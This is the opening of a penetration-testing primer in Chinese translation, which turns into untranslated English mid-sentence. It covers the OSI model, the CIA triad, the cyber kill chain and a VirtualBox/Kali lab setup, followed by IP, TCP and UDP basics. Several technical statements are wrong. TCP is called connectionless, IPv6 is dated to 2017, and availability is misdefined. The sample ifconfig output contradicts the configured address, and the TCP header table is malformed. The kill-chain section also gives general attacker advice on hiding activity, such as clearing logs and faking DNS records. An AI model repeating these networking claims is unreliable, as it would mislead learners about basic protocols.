

# 网络安全
用于渗透测试的Python

Travis Lothar Czech

Solis Indago

© 版权所有 2021 Travis Lothar Czech // Solis Indago - 保留所有权利。

以电子方式或印刷格式复制、复制或传播本文档的任何部分均属非法行为。严禁录制本出版物。

## 献词

多年来，我遇到了许多激励我的人。但有两位对我的网络安全职业生涯影响最为深远。

第一位是 Della Meness，当我离开信息技术领域时，她帮助我重新找到了对技术的热情。她还提醒我为何再次投身于此，并一直是我坚定的支持者。

第二位是我的父亲，他始终是我所有想法和商业努力的坚定支持者。更重要的是，他一直是我写作的动力。从修改我的作业到我从未让他人阅读的众多短篇小说，他都给予了我莫大的支持。

我谨以此书献给他们，以表达对他们支持的感激之情。

## 目录

- [引言](#)
- [第1章](#) ________ 3
    - 网络安全简介
- [第2章](#) 9
    - 虚拟机管理程序与虚拟机
- [第3章](#) ________ 33
    - 网络简介
- [第4章](#) ________ 42
- [第5章](#) ________ 63
- [结论](#) ________ 83
- [参考文献](#) ________ 84

## 引言

感谢您购买本书，并祝贺您迈出了激动人心的冒险之旅的第一步。在这段旅程中，您将学习如何将Python作为渗透测试职业生涯的支柱。

Python是一种功能极其多样的脚本语言，广泛应用于数据科学、机器学习、Web开发，当然，还有网络安全！

多年来，我学习并使用过多种计算机编程语言。我从高中时的Visual Basic开始。基于在那里学到的原理，我转向了PHP、JavaScript和HTML进行Web开发。后来，我学习了一门计算机科学课程，要求我们学习Java，并自学了Python、C和C++。

每学习一门语言，我都能学到新的、令人兴奋的知识。我掌握的技能具有可迁移性，让我的生活更加轻松。这些语言改变了我思考计算机和工作的方式。我用它们来自动化单调的工作、运行模拟，甚至学习新技术。

我曾用Python学习机器学习和加密货币。我甚至将这两种技术结合起来进行市场分析和预测。然而，迄今为止，我最喜欢Python的用途还是在信息技术和网络安全领域。

在本书中，我们将回归基础，探讨网络安全背后的一些理论及其在Python应用中的体现。然后，我们将介绍什么是编程语言、您的第一个Python程序，最后以几个您可以纳入个人Python库的程序作为结束。

## 第一章：基础训练

是时候开始了！在本章中，我们将介绍开放系统互连（OSI）模型，以及它在网络安全和您未来的Python渗透测试（pentesting）中的重要性。接着，我们将转向CIA三元组，然后是网络杀伤链。

让我们坐上时光机，回到20世纪70年代初，那时新技术开始涌现。这些技术本质上是专有的，由IBM等巨头公司开发。研究人员很快意识到需要某种标准化。于是，1977年，国际标准化组织（ISO）开始着手开发类似OSI模型的东西。到了1978年，一位名叫Hubert Zimmermann的人重新定义了一个草案标准，并于1980年由ISO发布。

在1983年至1984年间，它进一步完善为我们现在所知的七层OSI模型（大家都喜欢七层蘸酱）。

现在，我们来谈谈OSI模型到底是什么。OSI模型基本上是计算和电信系统功能的参考框架。它通过设定一些标准，使电信和计算机更易于开发和理解。它是一个基于七层的模型，应用层（第7层）在顶部，物理层（第1层）在底部。

**第7层**是应用层。这一层通常被定义为人机交互层。我们都听说过App Store或Google Play商店里的应用。从网页到手机上的应用，都有一个应用层。然而，终端窗口或命令提示符也可以被视为应用层。您，作为用户，通过这一层输入数据并接收数据。

上图展示了通过应用层向用户渗透和窃取数据的过程。一些利用方法实际上针对或拦截应用层，导致最终用户无法获得预期的结果。或者使用看起来像您银行网站的欺诈网站。能够测试应用层非常重要，以确保没有漏洞，并且用户能以正确的方式获得正确的信息。接下来我们要讨论的是表示层。

**第6层**是表示层。这一层负责处理信息，以便在应用层显示。它格式化和结构化信息，然后将其传递给表示层。传输和解释这些信息的方法之一是通过超文本传输协议（HTTP）。是的，没错，您知道那个在网址前面的字符串吗？那就是从服务器向您的客户端/Web浏览器传输信息的协议。所以，在地址http://www.google.com/中，http部分标识了协议。从这一层，我们进入会话层。

**第5层**是会话层。可以把它想象成在一个派对上，您遇到一个新朋友，然后握手。当您这样做时，您是在发起一次对话。你们谈论最新的科技新闻，讲一些故事。然后，您想继续认识新朋友，于是你们互相寒暄、握手并离开。这一层涉及发起通信、管理通信，甚至提供一定程度的错误纠正。这一层的另一个酷炫之处在于它还处理加密和安全性。如果您听说过SSL/TLS，您就对互联网上的加密有所了解。这一层就是处理加密和执行验证的地方。从会话层，我们进入传输层。

**第4层**是传输层。这一层处理系统之间的数据传输。我们有流量控制、数据请求重传、数据包传输序列以及许多其他与传输相关的内容。这一层使用的一些协议是TCP和UDP。对于渗透测试来说，这是我们最喜欢的一层之一。通过这一层，您可以执行中间人攻击等操作。我们还将在第三章中更详细地介绍这一点。然后，我们从第4层进入网络层。

**第3层**是网络层。如果您对网络硬件感兴趣，这一层非常有趣。我们看到的最常见的、运行在这一层的设备之一，就是路由器！没错。就是我们通常认为的那个神奇的黑色Wi-Fi和互联网盒子。这一层就是如此。它是创建和管理您的网络连接的层。它在网络段之间路由帧、数据包、数据报。它还处理逻辑地址和名称到物理地址的转换。您可以使用设备来拦截或破坏这一层（这属于另一本书的内容）。从这一层，我们进入数据链路层。

**第2层**是数据链路层。这一数据链路层功能繁多，你记得我在上一层提到过帧吧？没错，这就是它的来源。该层负责在同一个网段内，将帧从一台主机传输到另一台主机。因此，网络层处理的是网段到网段的通信，而数据链路层则停留在网段内部。它还确保物理链路的可靠性。这里还有一个叫做媒体访问控制（MAC）地址的概念。这个MAC地址就是主机的物理地址。数据链路层帮助根据MAC地址来识别主机。有一个很酷的硬件设备工作在这一层，它叫做交换机或网络交换机。从这一层，我们进入最后一层——物理层。

**第1层**是物理层。物理层就是你能触摸到的一切。电缆、引脚、电气规范，以及通过物理介质传输数据。集线器和中继器在这一层工作。这是OSI模型中的最后一层。

下图展示了OSI模型每一层的一些协议和设备示例。

![](img/b8aa3a658fc105ab7c8f81194080bcf6_14_0.png)

这个关于OSI模型的简要介绍，并不是要让你成为这方面的专家。随着时间的推移，你会更加熟悉它，以及如何在你作为网络安全专家的职业生涯中更好地利用它。关键要点是：信息的发送是有步骤的，你可以在每一层拦截或利用漏洞。从物理访问到软件缺陷，都可以成为你的切入点。

本章的下一个主题是CIA三元组（机密性、完整性、可用性）。这个概念是信息安全理论的一部分。它规范了信息应如何保持可用、维护其完整性以及保密级别等相关概念。这些概念源于不同时期。包括1976年的一篇论文（美国空军）和1980年的另一篇（军事计算机系统）。这些原则相互关联，并根据信息内容和系统功能进行权衡。一个常见的问题是哪个最重要，我把答案留给你……读者。

**机密性**位于三元组之首，但不一定是最重要。指导机密性的原则可以有多种定义方式。政府和国防机构以多种方式定义机密性。我们有安全分类，例如：限制、秘密和宇宙绝密。甚至还有保护级别，例如：受保护A级、受保护B级和受保护C级。一些机构使用风险评估或损害测试。这些测试的一些要求是：*如果被泄露，可合理预期会对非国家利益造成损害。* 如果分类不当，信息或系统可能会遭受未经授权的访问，或被不当处理。这将使你，渗透测试人员，更容易访问信息或系统。这也可能导致信息丢失或被盗，因为未经授权的人员访问了本应是特权信息的内容。然而，过度分类信息也存在危险。通过提高分类级别，你可以减少员工或用户需要访问的信息。请记住，当我们转向另外两个原则时，机密性会如何影响它们。

**完整性**是三元组中的下一个原则。到现在我们都听说过区块链或比特币。嗯，完整性是区块链技术的重要组成部分。通过一个公开管理的、使用加密技术的账本，我们有成群的数字系统在验证这些不断增长的账本上所有交易的有效性。这个原则的核心是确保未经授权的一方不会更改、损坏或删除信息。如果发生了，那也不是不可逆的。这可以通过冗余和备份来处理。这自然地过渡到下一个原则。

**可用性**是三元组中的最后一个原则。这个原则规定了谁可以访问信息和系统。在在线银行和云存储的时代，可用性达到了前所未有的高度。然而，随之而来的是风险。我们不希望错误的人访问我们的个人信息、私密照片或我们银行账户中的负余额。那是给我自己看的。为此，我们需要确保有适当的认证系统到位。正确使用加密技术，并对数据进行正确分类，以便我们的员工能够访问他们工作所需的内容。

我不能肯定地说一个原则胜过所有其他原则。然而，我可以肯定地说，正确管理每一个原则都极其重要。必须制定正确的程序来管理你的信息安全。教育需要发挥作用，并且请记住，作为渗透测试人员，用户或组织未能正确遵守CIA三元组，就给了你利用漏洞的机会。

既然我们已经介绍了一些更基础的内容，我们现在将进入网络安全特定内容。在讨论网络杀伤链之前，我们将先介绍什么是杀伤链。按照真正的军事风格，一切都必须有定义和万无一失的流程。杀伤链是一个军事概念。这个概念与如何规划和执行攻击有关。美国军方使用*四个F*：发现、定位、交战、消灭。这可以进一步解释为：目标识别、向目标派遣部队、决定并下达攻击目标的命令，最后是摧毁目标。

加拿大武装部队使用所谓的战斗程序和七部分战斗演练。战斗程序包括十六个步骤：接收预警命令、快速时间估算、快速地图估算、接收命令、任务分析、发布预警命令、详细时间估算、详细地图估算、计划并实施侦察、完成估算和计划（进行回传简报）、发布补充预警命令、准备并发布命令、协调下属活动和需求、监督部署、执行任务、进行行动后评估。这是一个非常详细的规划框架，但你会看到它与网络杀伤链的关联。再加上七部分战斗演练：准备战斗、对敌有效火力做出反应、定位敌人、赢得交火、接近、突击和巩固，这些都可以帮助你制定应对或响应网络威胁的策略。

早在2011年，洛克希德·马丁公司基于军事杀伤链，为网络作战制作了一个框架。这是为了帮助我们更好地定义和理解攻击的各个阶段，并为那些操作人员执行攻击提供指导。参考下图，我们将介绍网络杀伤链的各个阶段。你会注意到我使用了两套不同的术语。这是因为当我学习网络杀伤链时——我是在四所不同的学校学习的，它们使用了两套不同的命名约定。所以，如果你在职业生涯中看到差异，不要惊讶——实践是相同的。

![](img/b8aa3a658fc105ab7c8f81194080bcf6_20_0.png)

网络杀伤链有七个或八个阶段（取决于你选择的模型）。每个阶段都与前一个或后一个阶段同等重要。通过将其分解为易于理解的阶段，可以消除领导或规划行动时可能产生的畏惧感。第一个阶段是侦察。

**侦察**是八个阶段中的第一个。这是团队或单独攻击者被动或主动收集信息的地方。被动进行时，没有任何可检测到的交互；而主动进行时，你可以访问系统、网络或人员。针对此阶段的防御措施包括防火墙、监控（主动或被动）、员工或用户教育、可疑数字活动的报告措施，以及遵守CIA三元组。完成此阶段后，你将进入入侵阶段。

**入侵/武器化**是第二阶段。发现一个切入点后，你就要利用它。这可以通过使用病毒、零日漏洞甚至人员来实现。可以通过教育活动来帮助预防，通过识别威胁。可以使用检测工具（安全软件），并限制普通用户使用管理员账户。一旦入侵成功，它就现在进入交付阶段。

**交付/利用**是第三个阶段。这是攻击的发起阶段，可能会使用多种感染方式。从网络钓鱼攻击、利用硬件或软件漏洞、直接入侵（开放端口或接入点），甚至是在停车场遗留一个USB设备，都属于此类。定期的安全更新和补丁可以用于防范此类攻击。教育（这在整个过程中都很常见），或使用净化机器（在将USB设备或文件接入网络系统前进行清理的计算机）也是有效手段。开展渗透测试活动以发现薄弱环节同样是一种很好的实践。交付完成后，我们将进入安装阶段。

**权限提升/安装**是第四个阶段。在此阶段，我们将安装恶意软件或提升权限。这将使我们获得后门，甚至在主机或网络上获得管理员权限。我们甚至会创建脚本文件、更改/修改安全证书、添加自己的域名服务器信息，或寻找更多漏洞。更新设备、使用安全软件以及进行系统扫描可以防范或抵御此阶段。此阶段完成后，我们可以进入横向移动阶段。

**横向移动**是第五个阶段。在此阶段，你的目标应该是获取更多权限并访问更多数据。你甚至可以在被入侵的网络中移动并获得多个立足点。在此阶段你会进行的一些操作包括暴力破解攻击、利用密码漏洞以及提取凭证。防御措施可以包括网络分段、不使用共享账户、遵循密码最佳实践以及审计可疑活动。完成此阶段后，就该进入命令与控制（C2）阶段了。

**命令与控制（C2）/混淆**是网络杀伤链的第六个阶段。在此阶段，你通过确保与外部服务器的通信来巩固你的立足点。你还必须掩盖踪迹并隐藏你的活动。通常，与服务器的通信会通过外部网络路径上的HTTPS进行。这将允许你使用HTTP头来规范化流量。不要有太多活动指向同一个IP地址，这可能会导致你被发现。限制活动量，并且你可以使用伪造的DNS记录，使流量看起来像是流向已知站点。清除日志、创建虚假痕迹或更改元数据有助于混淆你的活动。入侵检测系统和代理可以帮助防御此阶段。完成此阶段后，你可以进入执行阶段。

**执行/拒绝服务**是你的第七个阶段。你的攻击范围可以从加密数据（勒索软件）、数据窃取（iCloud照片库或银行信息）、数据销毁（FBI通缉名单）不等。如果你在执行破坏性操作，你将破坏对系统的访问，以防止你的攻击被识别。你还可以制造虚假事件，将注意力转移到其他系统。这也可能是执行DDoS攻击的阶段。防御措施包括将事件响应手册（IRP）作为标准操作程序（SOP）的一部分。编写良好的安全软件以及及时分析警报也很重要。如果你不执行破坏性操作，你会窃取数据然后结束。然而，如果你执行，那么下一阶段将是第八阶段。

**数据窃取**是第八个也是最后一个阶段。这简单来说就是将数据从系统中取出。如果需要，完成掩盖踪迹并结束操作。要防御此阶段，你必须建立监控和报告系统。此外，教育和安全软件也很重要。不要只关注基于主机的安全。你的网络和应用程序也需要内置安全性。

使用八阶段还是七阶段的网络杀伤链并不重要。甚至创建你自己的框架也不重要。规划你的攻击并在整个过程中进行调整很重要。你在侦察阶段获得的信息越多，你的攻击就越有效。熟悉这些框架也将帮助你扮演防御者的角色。你将能够进入攻击者的思维，弄清楚他们处于哪个阶段以及他们的目标是什么。

我个人使用八阶段/八部分，因为它更精细一些。然而，两者都有效。当我在团队环境中工作时，我还会实施一个简化版的战斗程序。这让我和我的团队能够保持一致并相互告知。从训练到演练我们的攻击和防御，所有这些都有助于形成更具凝聚力的团队环境。

在本章中，我们介绍了OSI模型、CIA三元组和网络杀伤链的基础知识。在接下来的章节中，我们将把它们融入本书的主要目的：*Python渗透测试*。本章并非要掌握这三个主题，而是让你熟悉它们。

## 第二章：搭建虚拟环境

在我们开始实际编写代码并运行自制的漏洞利用程序之前，你需要知道如何构建自己的数字沙箱。这正是本章的内容。在本章中，我将向你介绍什么是虚拟机管理程序及其演变。你的战斗站需要的一些使其工作的技术，以及什么是VirtualBox。我还加入了几个其他主题，包括磁盘镜像以及一些对你有用的终端/控制台命令。

所以黑板上的第一件事是虚拟机管理程序技术。但在定义它之前，我想向你介绍两个词（是的，我知道我之前说过），第一个是*主机*或*主机机器*：这是一个网络设备或计算机，就虚拟机管理程序而言，这是计算机本身或*主机操作系统*。然后我们有*客户机*或*客户机操作系统*：这是在主机上运行的操作系统，或虚拟机。这适用于本主题，因为虚拟机管理程序是一个管理计算机上客户机操作系统或虚拟机的程序。

对很多人来说，谜题是“什么是服务器，什么是客户端”。好吧，我将尝试为你澄清这一点。在硬件方面其实没有区别。任何计算机都可以是服务器、客户端，甚至两者兼是。真正的区别在于软件。服务器通常具有操作系统或某种软件，使其专门化于某些使其成为服务器的功能。例如，我可以在个人计算机上下载一个叫做xamp的东西，它将允许我运行一个简单的Apache和MySQL服务器。然后我可以打开一个网页浏览器，作为客户端访问我个人计算机上的服务器。服务器也可能拥有更可靠的硬件，专门设计用于服务器操作。然而，如今我们倾向于使用运行虚拟服务器的集群和云。这就引出了虚拟化！

在20世纪60年代到70年代，虚拟机管理程序主要出现在IBM开发的大型计算机上。它们的目的是测试新技术或操作系统。在90年代，我们开始看到DOS和Windows在x86架构上被虚拟化。97年，我们看到了Virtual PC for Mac的发布，然后在98年VMware提交了专利申请，99年发布。从那时起就迅速发展起来。

你必须在计算机的BIOS（基本输入/输出系统）/UEFI（统一可扩展固件接口）设置中启用几个选项。这些选项对于Intel是：VT-x和VT-d。对于AMD则是：AMD-V和AMD AVIC。只有在你的系统允许的情况下才能启用它们。你需要通过F10（F12、F2或Del）键进入系统设置实用程序，具体取决于你的主板。下面是一些可能出现的示例。

一旦你启用了虚拟化技术（如果可用），我们必须获取一个虚拟机管理程序。如果你使用的是 Windows 专业版，你可以使用内置的 Hyper-V 管理器。然而，由于其不稳定性——我们将使用 Oracle VirtualBox（virtualbox.org）。你可以从他们的网站下载它，我总是会安装 VirtualBox 扩展包，因为它提供了额外的支持和功能。下载完这两个文件后，安装 VirtualBox，但不要启动它。通过点击打开来安装扩展包。它将打开 VirtualBox 并安装/升级扩展。关闭所有内容并重启计算机（只是为了确保没有问题）。

我们将跳过 VirtualBox 的详细介绍，转而介绍磁盘映像和 ISO 是什么。所以，我们要谈的第一件事是磁盘映像。想象一个盒子。盒子里面有一堆物品。这些物品是卷或存储设备的内容和结构之类的东西。现在，让我们介绍什么是 ISO（*.iso）。ISO 是一种磁盘映像文件类型。这些通常用于创建安装介质。不过，我们不必将操作系统安装到物理计算机上。我们可以将其安装到带有虚拟硬盘的虚拟计算机上。这个虚拟硬盘将存储在你计算机上的一个文件中。我们可以使用 ISO 并将其挂载到 VirtualBox 中的虚拟磁盘驱动器，然后将 Windows 或 Kali Linux 安装到虚拟计算机上。

接下来我们必须做的是获取这些磁盘映像，以便我们可以将它们安装到虚拟机上。你可以从 Microsoft（microsoft.com/en-ca/software-download/windows10）免费获取 Windows 10 磁盘映像。你也可以从 Offensive Security（kali.org/get-kali/#kali-virtual-machines）免费获取 Kali Linux。我建议获取 VirtualBox 版本（默认用户名和密码是 *kali*）。

是时候接近更有趣的内容，让这些操作系统在 VirtualBox 中运行起来了！让我们从 Windows 10 开始，不过首先你应该知道此时发布的 VirtualBox 版本是 6.1.3。你需要点击 *新建* 按钮并填写提示。在名称下，我将其命名为“*Win10 - 渗透测试*”。然后选择一个文件夹位置。我更喜欢将其存储在较大的驱动器上。所以我把它放在第二个比我安装驱动器更大的固态硬盘（SSD）上。我将使用 Windows 10（64 位）版本。因此在 *类型* 下选择 *Microsoft Windows*，然后 *版本* 应该是 *Windows 10 (64-bit)*。然后点击 *下一步* 按钮。你会得到一个 *内存大小* 的提示。手动输入 4096 或使用滑块选择它，然后点击 *下一步*。默认情况下，它会跳转到 *现在创建虚拟硬盘*，如果没有——选择该单选按钮然后点击 *创建*。我使用 *VDI（VirtualBox 磁盘映像）*，你也应该这样做。点击 *下一步* 获取下一个提示。这里应该选择 *动态分配*。这样当虚拟硬盘需要更多空间时，它会增长。这可以防止因系统空间不足而导致的错误。建议为 Windows 10 安装分配 50.00GB，所以我将其保留在此并点击 *创建*。

现在是时候在虚拟机（VM）上实际安装 Windows 10 了。如果你还没有制作磁盘映像/ISO——使用你下载的工具来制作。运行 *媒体创建工具*。它会显示以下屏幕：

一旦你接受协议，它会准备一些其他内容。然后它会显示另一个屏幕：

你想创建安装媒体，并 *使用此电脑的推荐选项*。然后你将创建一个 *ISO 文件*。它会询问你将文件保存到哪里。保存到你能记住的地方。它会下载文件，并在完成后提示你。

现在你准备好将其添加到你的 VM 并开始安装过程了！那么我们开始吧。在 VirtualBox 中右键单击 VM 并选择设置：

在 *系统* 下，确保 *启动顺序* 中的 *光驱* 被选中。然后转到 *显示* 部分，确保 *显存* 设置为 *128MB*。然后在 *存储* 下，应该有一个显示为“空”的设备。选择它：

右侧有一个小蓝色磁盘图标。点击它，然后选择 *选择虚拟光盘文件...* 找到你的 *Windows.iso*（Windows 10 磁盘映像）。选择安装介质（Windows 10 ISO）后，你可以点击确定。你可以在 *系统 > 处理器* 部分做的另一个选项是将处理器数量增加到两个或更多。这取决于你的计算机能承受多少。

现在是时候启动 VM 了。双击它，一个窗口会弹出。默认情况下，它应该会开始 Windows 10 安装提示。不用担心密钥，因为这无关紧要。你将使用试用版进行测试。按照提示操作，直到你登录到 Windows 10。设置可能需要几分钟时间，具体取决于你计算机的速度，并且可能需要重启几次才能准备好。一个方便的提示是，默认情况下，*右 Ctrl* 是他们所说的主机键。这将允许你执行一些命令，其中之一是让你的鼠标离开 VM。创建用户账户并登录后，你就可以安装客户机工具了。屏幕顶部会有一个名为 *设备* 的菜单选项。点击它，然后选择底部附近写着 *插入客户机增强功能 CD 镜像...* 的选项。点击任务栏中的文件夹图标，然后从左侧选择 *此电脑*。你会看到一个图标，它将被命名为 *CD 驱动器 (D:) VirtualBox Guest Additions*。双击它并安装增强功能。作为安装的一部分，它会要求你重新启动。然而，一旦你回到 Windows——你会注意到性能有所提升。

你可以让它继续运行，同时转到 Kali 安装。Kali 安装的酷之处在于，你实际上可以双击文件，它几乎会自动创建一个 VM。所以这就是我们要做的。双击 *Kali Linux.ova* 文件，你会得到一个提示。选择你想要的安装位置。类似于 Windows 10 安装，如果可能的话，你会想将其存储在另一个驱动器上（与 Windows 10 相同的那个）。然后点击 *导入*，然后点击 *同意*。它将开始导入过程。启动进入 Kali 并使用凭据用户名：*kali* 密码：*kali* 登录。进入 Kali 后，打开终端：

这个终端是一个极其强大的工具，是我在 Linux 中做很多事情时的首选工具。然而，它并不是完成任务的唯一方式。如果你更喜欢使用图形界面——我们大部分要做的事情都可以通过这种方式完成。在终端中输入：*sudo -s*，然后输入密码。这将使此终端会话以 root 权限保持提升状态。我们要做的第一件事是根据需要更新和升级系统。所以，首先运行 *apt update*。完成后运行 *apt upgrade*。这将确保你的系统及其所有软件包都是最新的。接下来，我们将通过运行 *apt install net-tools* 来安装 ifconfig 实用程序。这个实用程序将协助我们将在本书中做的一些事情。完成后，关闭你的两个 VM，因为我们想为你的 VM 添加本地网络连接。

我们需要在 VirtualBox 中创建 *本地网络*。我们将首先通过转到 *文件* 然后 *偏好设置...* 来完成此操作：

然后我们需要转到 *网络* 并添加信息。点击绿色加号符号 🟢，然后对于 *网络名称*：输入名称

it "*Local Network*" and for *Network CIDR*: we'll put in "192.168.179/24" and select the option for *Supports DHCP*.

![](img/b8aa3a658fc105ab7c8f81194080bcf6_40_0.png)

First, right-click on one of the VMs and go into settings. Then click *Network* and open the *Adapter 2* tab. Where it says *Attached to*: change it to *NAT Network*. I named mine, "LAN". Then you can click OK and repeat on the other VM. Now you can start them both back up.

On the Windows 10 VM, we're going to configure some options. We want to go to *Control Panel > Network and Internet > Network Connections*. By default the second adapter will be named Ethernet 2. However, I will rename mine to "*Local Connection*" so I don't get too confused. Then you want to right-click and go to *Properties*. Then double-click *Internet Protocol Version 4 (TCP/IPv4)*. There is a selection that lets you manually set the address called *Use the following IP address:*. Change it to that, and set it to 192.168.179.10. Set the *Default gateway* to 192.168.179.1 and *Preferred DNS Server* to the same.

![](img/b8aa3a658fc105ab7c8f81194080bcf6_41_0.png)

Then you want to right-click the start menu and click *Windows PowerShell (Admin)*. In PowerShell run *Set-NetConnectionProfile -interfacealias "Local Connection" -NetworkCategory Private*.

On the Kali machine, right-click the network icon at the top right of the screen. It might be a spinning wheel if it is looking for a connection, otherwise it will look like an ethernet adapter. Select *Edit Connections...* Then double-click *Ethernet connection 1*. Change the name to "Local Connection". Under IPv4 Settings change Method to Manual. Then Add Address 192.168.179.11. I also added Netmask 255.255.255.0 and then saved it. The default gateway and DNS should be 192.168.179.1.

![](img/b8aa3a658fc105ab7c8f81194080bcf6_42_0.png)

Let's check our connections. When you run ifconfig on Kali, you should get the following:

```
eth1: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 192.168.179.10  netmask 255.255.255.0  broadcast 192.168.179.255
        inet6 fe80::2d64:395b:a193:797f  prefixlen 64  scopeid 0x20<link>
        ether 8a:d5:8c:22:80:65  txqueuelen 1000  (Ethernet)
        RX packets 59  bytes 13200 (12.8 KiB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 316  bytes 31868 (31.1 KiB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

Then on Windows 10 you should also get something similar to:

```
Ethernet adapter Ethernet:

   Connection-specific DNS Suffix  . : 
   Link-local IPv6 Address . . . . . : fe80::214c:2deb:b99d:bf5d%3
   IPv4 Address. . . . . . . . . . . : 192.168.179.10
   Subnet Mask . . . . . . . . . . . : 255.255.255.0
   Default Gateway . . . . . . . . . : 192.168.179.1
```

Once you have that set-up, we'll verify it with the ping command. So, in the cmd or command console in Windows 10, type ping 192.168.179.11 and you should get the following result.

```
Pinging 192.168.179.11 with 32 bytes of data:
Reply from 192.168.179.11: bytes=32 time=1ms TTL=64
Reply from 192.168.179.11: bytes=32 time<1ms TTL=64
Reply from 192.168.179.11: bytes=32 time<1ms TTL=64
Reply from 192.168.179.11: bytes=32 time<1ms TTL=64

Ping statistics for 192.168.179.11:
    Packets: Sent = 4, Received = 4, Lost = 0 (0% loss),
Approximate round trip times in milli-seconds:
    Minimum = 0ms, Maximum = 1ms, Average = 0ms
```

Then, in Kali open the terminal and ping 192.168.179.10 and you should get a similar result to the following.

```
┌──(kali㉿kali)-[~]
└─$ ping 192.168.179.10
PING 192.168.179.10 (192.168.179.10) 56(84) bytes of data.
64 bytes from 192.168.179.10: icmp_seq=1 ttl=128 time=0.693 ms
64 bytes from 192.168.179.10: icmp_seq=2 ttl=128 time=0.523 ms
64 bytes from 192.168.179.10: icmp_seq=3 ttl=128 time=0.815 ms
64 bytes from 192.168.179.10: icmp_seq=4 ttl=128 time=0.584 ms
```

We've confirmed our network connection and have access to the internet as well. Normally I'd do it only as an internal network. However, for future purposes having the internet connection will be nice.

In this chapter we have covered what a hypervisor is and how to use it. Getting your disk images, and what they are. Installing virtual machines in VirtualBox, and some basic networking. We even touched on a couple commands that you can use.

The skills you have learned are not just important for following along with the book, however also setting up your own testing environments. Before putting any testing tools to work, you should test them on your own virtual machines. This not only helps you run quality testing, however validating the exploits and learning how to defend against them. Using virtual machines is also a great way to test out new technologies before implementing them in a production environment.

## 第三章：沟通是关键

In the last chapter we covered a little bit of the practical by setting up a couple virtual machines and networking them together on their own virtual Local Area Network (LAN). There was a lot of button clicking, and command typing—which I find fun. However, now it is time for some theory. This theory will come in the form of what Internet Protocol (IP) addresses are, the two versions of IP we'll be dealing with, a couple communication protocols like TCP and UDP, and even a little bit of information about encryption. We'll even touch on the topics of frames, datagrams, and packets.

It was a long time ago in a lab far far away, on a dark and stormy night. Just kidding, I honestly have no clue what the weather was like. However, it definitely was awhile ago. Somewhere around 1974 these two gents named Vinton Cerf and Robert Kahn introduced a protocol called Transmission Control Protocol (TCP). This was a connectionless datagram service that fell under Internet Protocol (IP). IP being a network layer (layer 3) protocol.

These Vint, and Bob published a paper through the *Institute of Electronics Engineers (IEEE)* called *A Protocol for Packet Network Intercommunication*. It described a protocol for sharing resources using packet switching through network nodes. TCP was a big part of it. The model they described became known as the *Department of Defense (DoD) Internet Model* and *Internet Protocol Suite (TCP/IP)*.

Fast forward to 1978 where the Internet Protocol Version 4 (IPv4) specification came out, and then in 1981 it became the dominate version. Which is still the most common version we use today. IPv4 has quite a bit in it. However, we'll start off by explaining how the addresses work.

IPv4 addresses come in 32-bit number schemes with 8-bit fields. This is denoted in a dotted-decimal format. It is broken up into a network and host part.

![](img/b8aa3a658fc105ab7c8f81194080bcf6_46_0.png)

IP addresses are unique numbers, that act as an identifier for a computer or device on a network. Usually assigned by an Internet Service Provider (ISP) or DHCP server. Subnets are networks within a network so to speak (not going into great detail here). Subnets help with the problem where we have a limited number of IPv4 addresses available. Because now your network can have an IP address, however everything within the local network can have local IP addresses and still function on the greater internet. So now your IPv4 network will have a netmask (subnet mask). For instance, your network can have a subnet mask of 255.255.255.0 which can be denoted by a CIDR of 192.168.0.0/24. You'll hear a term called "default gateway". This gateway is a piece of networking hardware that facilitates communication between networks. This device is normally given to you by your ISP and commonly known as a router (the magic internet box). The routers IP address to the local network is known as the default gateway (address). An example would be 192.168.0.1. Normally it is the first IP address in the range. The last IP address would be the broadcast address. The broadcast address is normally the last one in the IP range. This is a brief explanation of IPv4 and how it applies to networking.

然而，现在是时候转向 IPv6 了。

IPv6 大约在 2017 年推出（草案于 1998 年），旨在解决 IPv4 的 IP 地址有限问题。它使用 128 位地址，这大得惊人（2^128 或 340 万亿亿亿）。IPv6 用十六进制表示，分为八个部分。你有一个 48 位的部分作为前缀，一个 16 位的部分作为子网 ID，以及一个 64 位的部分作为接口 ID。

IPv6 的一些优势包括简化的头部、更高效的路由聚合、自动配置、IP 安全（IPsec）、改进的移动支持以及增强的组播功能。既然我们对 IP 和 IP 地址有了更多了解，我们可以谈谈数据包是什么了。

数据包是网络通信的基本单位。我把数据包想象成邮件中的信件。它们包含从源到目的地的所有寻址信息、邮寄方式以及信封内的所有数据。数字数据包非常相似。它包含目标地址、源地址、协议、数据和错误校正。

数据包通常太大，无法一次性传输。当这种情况发生时，它们会作为分片发送。网络层负责处理数据包的分片。网络层确定分片大小，创建头部，将分片封装在头部中，然后发送到下一层。

我们还有帧，它与数据包类似。帧存在于数据链路层。在帧中，你会添加一些额外的字节。

数据报（我喜欢这个词）代表网络中的传输数据单元。所有数据都被分解成称为数据报的更小单元。这是在传输层完成的。与面向数据包的 TCP 不同，UDP 使用数据报。

在讨论完数据包、帧和数据报之后，我们将介绍 TCP。TCP 是一种用于在网络上传输数据包的协议。文件传输协议（FTP）、超文本传输协议（HTTP）和简单邮件传输协议（SMTP）都使用 TCP。它使用三次握手来建立连接。客户端发送一个同步（SYN）数据包。服务器发送一个同步确认（SYN-ACK）数据包。然后客户端发送一个 ACK 数据包。

TCP 依赖于数据发送和接收的确认以及客户端和服务器的确认。这是通过使用唯一标识符或编号来完成的。所有这些信息都包含在 TCP 头部中。

| 位 | 0-12 | 16-31 |
|---|---|---|
| 0 | 源端口 | 目标端口 |
| 32 | 序列号 | |
| 64 | 确认号 | |
| 96 | 偏移量 | 保留 | 标志 | 窗口大小 |
| 128 | 校验和 | 紧急指针 |
| 160 | 选项 | |

需要关注的标志有：URG（紧急）、ACK、PSH（推送）、RST（重置）、SYN、FIN（结束）。你已经熟悉其中两个了。SYN 和 ACK 是三次握手的一部分。

TCP 是一种极其可靠的协议，但速度不如替代方案 UDP。因此，在选择使用哪种协议时，你必须权衡可靠性和性能，并根据任务最重要的方面进行选择。

用户数据报协议（UDP 或 UDP/IP）是另一种通信协议。它容忍丢失，且延迟低。像 IP 语音（VoIP）和域名系统（DNS）这样的系统使用此协议。与 TCP 不同，它不保证数据会传输或使用重传等功能。UDP 头部比 TCP 简单得多，因为它只包含源地址、目标地址、长度和校验和。

| UDP 头部 | | | | | | | |
|---|---|---|---|---|---|---|---|
| 0 - 4 | 5 - 8 | 9 - 12 | 13 - 16 | 17 - 20 | 21 - 24 | 25 - 28 | 29 - 32 |
| 源端口 | | | | 目标端口 | | | |
| 长度 | | | | 校验和 | | | |
